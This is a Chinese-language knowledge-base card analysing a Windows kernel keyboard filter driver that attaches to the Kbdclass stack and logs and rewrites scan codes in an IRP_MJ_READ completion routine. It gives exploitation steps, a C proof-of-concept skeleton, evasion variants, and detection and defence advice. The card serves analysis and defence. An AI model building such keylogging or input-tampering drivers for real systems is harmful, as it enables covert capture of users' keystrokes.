---
id: code-analysis-reverse-windows-kbdclass-filter-driver-irp-read-scancode-tamper
title: Kbdclass 键盘过滤驱动：绑定键盘类驱动设备栈，在 IRP_MJ_READ 完成例程读取并改写扫描码
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: kbdclass-filter-driver-irp-read-completion-scancode-tamper
tags:
- reverse
- windows
- kernel
- driver
- rootkit
- keyboard
- keylogger
- irp
- input-tamper
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: verifier-V1255
  verified_at: '2026-12-14T14:59:03+08:00'
  notes: 已对照原文与图03-13核对：ObReferenceObjectByName(\Driver\Kbdclass)、IoCreateDevice+IoAttachDeviceToDeviceStackSafe、IRP_MJ_READ 派遣、IoSetCompletionRoutine 完成例程改 MakeCode（0x1f->0x20，调试观察 0x1e）、卸载等待 gC2pKeyCount 归零均与原文一致；PoC 为按文章逻辑重写的骨架，未编译加载。
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-kbdclass-filter-driver-irp-read-scancode-tamper/
draft: false
kb_aliases:
- Kbdclass 过滤驱动
- 键盘过滤驱动
- IRP_MJ_READ 完成例程改扫描码
- 内核键盘记录
- 按键篡改驱动
- IoAttachDeviceToDeviceStackSafe 键盘
---

## 一句话结论

用 `ObReferenceObjectByName(L"\\Driver\\Kbdclass")` 取得键盘类驱动对象，遍历其 `DeviceObject/NextDevice` 并用 `IoCreateDevice` + `IoAttachDeviceToDeviceStackSafe` 插入自己的过滤设备，再把 `IRP_MJ_READ` 指向自定义 dispatch 并在其中挂 `IoSetCompletionRoutine`：键盘类驱动把扫描码写入 IRP 系统缓冲区后，完成例程按 `KEYBOARD_INPUT_DATA` 结构直接读取 `MakeCode/Flags` 并可改写 `MakeCode`，实现内核态按键截获与输入篡改；卸载时必须先摘除全部过滤设备并等待未完成读 IRP 计数归零，否则蓝屏。

## 原理

- **键盘设备栈**：Windows 键盘输入路径自下而上为 ACPI（PDO）→ i8042prt 端口驱动 → Kbdclass 类驱动；`csrss.exe` 的 RawInputThread 打开键盘设备栈顶端的设备对象并持续下发 `IRP_MJ_READ`。Kbdclass 位于类驱动层，把端口驱动采集的扫描码整理成 `KEYBOARD_INPUT_DATA` 数组写入读 IRP 的系统缓冲区，上层消费者从该缓冲区取键值。
- **过滤设备挂载**：`ObReferenceObjectByName` 以 `IoDriverObjectType` 打开 `\Driver\Kbdclass` 得到 `PDRIVER_OBJECT`，取其 `DeviceObject` 链表；对每个键盘设备对象 `IoCreateDevice` 创建同 `DeviceType/Characteristics` 的过滤设备，`IoAttachDeviceToDeviceStackSafe` 附加到该设备栈顶，并在设备扩展保存 `LowerDeviceObject`。此后发往键盘设备的 IRP 先经过过滤设备。
- **读 IRP 拦截**：`DriverObject->MajorFunction[IRP_MJ_READ]` 指向自定义 dispatch；dispatch 先 `IoCopyCurrentIrpStackLocationToNext` 复制 IRP 栈，`IoSetCompletionRoutine` 注册完成例程，再 `IoCallDriver` 交给下层。下层完成读请求后，完成例程在返回路径上执行，此时 `Irp->AssociatedIrp.SystemBuffer` 已填充 `KEYBOARD_INPUT_DATA` 数组，长度由 `Irp->IoStatus.Information / sizeof(KEYBOARD_INPUT_DATA)` 得到。
- **扫描码读取与篡改**：`KEYBOARD_INPUT_DATA` 的 `MakeCode` 是按下通码（弹起时 `Flags` 置位），完成例程可逐条读取并 `KdPrint` 记录，也可直接修改 `MakeCode`（示例把 `0x1f` 改成 `0x20`）后放行；由于完成例程位于类驱动之上、RawInputThread 消费之前，改写结果会传给所有上层消费者，实现按键替换/屏蔽。
- **卸载安全**：过滤设备摘除时若有未完成的读 IRP，Kbdclass 仍会向已删除设备下发请求导致蓝屏；因此卸载例程先遍历 `DeviceObject->NextDevice` 逐个 detach/delete，再循环等待全局未完成键数 `gC2pKeyCount` 归零（`KeDelayExecutionThread` 内核睡眠），确认没有在途请求后才返回。
- **成立前提**：需要 Ring0 驱动加载能力（测试签名、签名驱动滥用或 BYOVD 等）；Kbdclass 设备栈存在且未被其他过滤驱动占用；驱动需同时处理 `IRP_MJ_POWER`/`IRP_MJ_PNP` 以维持电源与即插即用流程。

## 触发条件

- 攻击者已能加载内核驱动（管理员 + 测试签名/有效签名/BYOVD/内核漏洞）。
- 目标系统使用 Kbdclass 键盘类驱动（标准 Windows 键盘栈），且过滤设备可附加到其设备栈顶。
- 驱动实现了 `IRP_MJ_READ` dispatch 与完成例程，并能正确转发其他 IRP 与处理卸载同步。
- 需要截获/篡改的输入走该键盘栈（PS/2 与多数 USB 键盘最终都经 Kbdclass；特殊过滤栈或远程输入需另论）。

## 利用步骤

1. `DriverEntry` 中 `RtlInitUnicodeString(&name, L"\\Driver\\Kbdclass")`，`ObReferenceObjectByName(&name, OBJ_CASE_INSENSITIVE, NULL, 0, IoDriverObjectType, KernelMode, NULL, &kbdDriverObject)` 取得类驱动对象。
2. 从 `kbdDriverObject->DeviceObject` 开始遍历 `NextDevice`：对每个设备 `IoCreateDevice(DriverObject, sizeof(DEV_EXT), NULL, target->DeviceType, target->Characteristics, FALSE, &filterDev)`，再 `IoAttachDeviceToDeviceStackSafe(filterDev, target, &lowerDev)`，把 `lowerDev` 存入设备扩展；继续处理下一个设备。
3. 设置 `DriverObject->MajorFunction[IRP_MJ_READ] = DispatchRead`，同时实现 `IRP_MJ_POWER`/`IRP_MJ_PNP` 转发。
4. `DispatchRead`：若 `Irp->CurrentLocation == 1`（已到栈底）返回 `STATUS_INVALID_DEVICE_REQUEST`；否则 `IoCopyCurrentIrpStackLocationToNext`、`IoSetCompletionRoutine(Irp, ReadComplete, DeviceObject, TRUE, TRUE, TRUE)`、`IoCallDriver(lowerDev, Irp)`。
5. `ReadComplete`：`NT_SUCCESS(Irp->IoStatus.Status)` 时取 `KeyData = Irp->AssociatedIrp.SystemBuffer`，按 `Information/sizeof(KEYBOARD_INPUT_DATA)` 遍历，记录 `MakeCode/Flags`，按需改写 `MakeCode`；若 `Irp->PendingReturned` 则 `IoMarkIrpPending`，返回原状态。
6. 以服务方式加载驱动并动态验证：Windbg 断在完成例程，观察 `KEYBOARD_INPUT_DATA.MakeCode`（如按下某键为 `0x1e`）与改写后的值；卸载时确认等待逻辑生效。

## PoC

按文章逻辑重写的挂载与完成例程骨架（仅用于理解，未编译/加载）：

```c
#define KBD_DRIVER_NAME L"\\Driver\\Kbdclass"

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
    UNICODE_STRING name; PDRIVER_OBJECT kbdDrv; PDEVICE_OBJECT target;
    RtlInitUnicodeString(&name, KBD_DRIVER_NAME);
    NTSTATUS st = ObReferenceObjectByName(&name, OBJ_CASE_INSENSITIVE, NULL, 0,
                                          IoDriverObjectType, KernelMode, NULL, &kbdDrv);
    if (!NT_SUCCESS(st)) return st;

    target = kbdDrv->DeviceObject;
    while (target) {
        PDEVICE_OBJECT filterDev = NULL, lowerDev = NULL;
        st = IoCreateDevice(DriverObject, sizeof(DEV_EXT), NULL, target->DeviceType,
                            target->Characteristics, FALSE, &filterDev);
        if (NT_SUCCESS(st)) {
            st = IoAttachDeviceToDeviceStackSafe(filterDev, target, &lowerDev);
            if (NT_SUCCESS(st)) {
                ((PDEV_EXT)filterDev->DeviceExtension)->LowerDeviceObject = lowerDev;
                filterDev->Flags |= target->Flags & (DO_BUFFERED_IO | DO_DIRECT_IO);
                filterDev->StackSize = target->StackSize + 1;
            }
        }
        target = target->NextDevice;
    }
    DriverObject->MajorFunction[IRP_MJ_READ] = DispatchRead;
    DriverObject->MajorFunction[IRP_MJ_POWER] = DispatchPower;
    DriverObject->MajorFunction[IRP_MJ_PNP] = DispatchPnp;
    return STATUS_SUCCESS;
}

NTSTATUS DispatchRead(PDEVICE_OBJECT DeviceObject, PIRP Irp) {
    PDEV_EXT ext = DeviceObject->DeviceExtension;
    if (Irp->CurrentLocation == 1) {
        Irp->IoStatus.Status = STATUS_INVALID_DEVICE_REQUEST;
        Irp->IoStatus.Information = 0;
        IoCompleteRequest(Irp, IO_NO_INCREMENT);
        return STATUS_INVALID_DEVICE_REQUEST;
    }
    IoCopyCurrentIrpStackLocationToNext(Irp);
    IoSetCompletionRoutine(Irp, ReadComplete, DeviceObject, TRUE, TRUE, TRUE);
    return IoCallDriver(ext->LowerDeviceObject, Irp);
}

NTSTATUS ReadComplete(PDEVICE_OBJECT DeviceObject, PIRP Irp, PVOID Context) {
    if (NT_SUCCESS(Irp->IoStatus.Status)) {
        PKEYBOARD_INPUT_DATA kd = Irp->AssociatedIrp.SystemBuffer;
        ULONG n = Irp->IoStatus.Information / sizeof(KEYBOARD_INPUT_DATA);
        gPendingKeyCount++;
        for (ULONG i = 0; i < n; i++) {
            KdPrint(("scancode=%x %s\n", kd[i].MakeCode, kd[i].Flags ? "up" : "down"));
            if (kd[i].MakeCode == 0x1f) kd[i].MakeCode = 0x20;  // 按键替换示例
        }
    }
    if (Irp->PendingReturned) IoMarkIrpPending(Irp);
    return Irp->IoStatus.Status;
}
```

卸载骨架：遍历过滤设备 `c2pDetach` 后 `while (gPendingKeyCount) KeDelayExecutionThread(KernelMode, FALSE, &delay);`，再删除设备。

## 变体与关联

- 变体：不挂完成例程，直接替换 `kbdDriverObject->MajorFunction[IRP_MJ_READ]` 为自定义函数并在卸载时还原原指针；效果相同，但更易与正常过滤驱动冲突。
- 变体：继续向下 hook `i8042prt` 的 `I8042KeyboardInterruptService`（端口层扫描码采集），可绕过只检查类驱动层的防护；USB 键盘对应 `Kbdhid`，设备栈不同。
- 关联：用户态 `DirectInput` 键盘记录 [[pentest-c2-keylogger-directinput-getdevicestate]]（同一目标、不同层）；文件系统过滤驱动挂载手法 [[code-analysis-reverse-windows-rootkit-fs-filter-attach-hide-file]]（同为 `IoAttachDeviceToDeviceStack` 设备栈过滤）；内核 syscall/SSDT hook [[code-analysis-reverse-windows-kisystemcall64-lstar-msr-hook]]。
- 边界：驱动签名强制/HVCI/PatchGuard 会阻止或检测未知驱动；EDR 可监控驱动加载与设备对象附加；部分安全键盘/远程桌面输入不经过本机 Kbdclass 栈。

## 检测与防御

- **检测**：用 WinObj/DeviceTree/`!devstack` 枚举 Kbdclass 设备栈，检查是否有未知过滤设备；对比 `\Driver\Kbdclass` 的 `MajorFunction[IRP_MJ_READ]` 与系统默认驱动地址；扫描驱动导入 `ObReferenceObjectByName`、`IoAttachDeviceToDeviceStackSafe`、`IoSetCompletionRoutine` 与 `KEYBOARD_INPUT_DATA` 字符串；监控服务创建与驱动加载事件。
- **防御**：启用驱动签名强制/HVCI、限制管理员权限与 BYOVD 面；使用 EDR 的内核回调/驱动完整性监控；对高敏感输入使用安全输入通道或硬件令牌；发现可疑键盘过滤驱动时卸载并离线取证。
- 说明：本卡是内核输入过滤机制分析，severity 记为 medium；仅用于授权的驱动分析、取证与防御研究，不提供可直接投放的完整驱动。
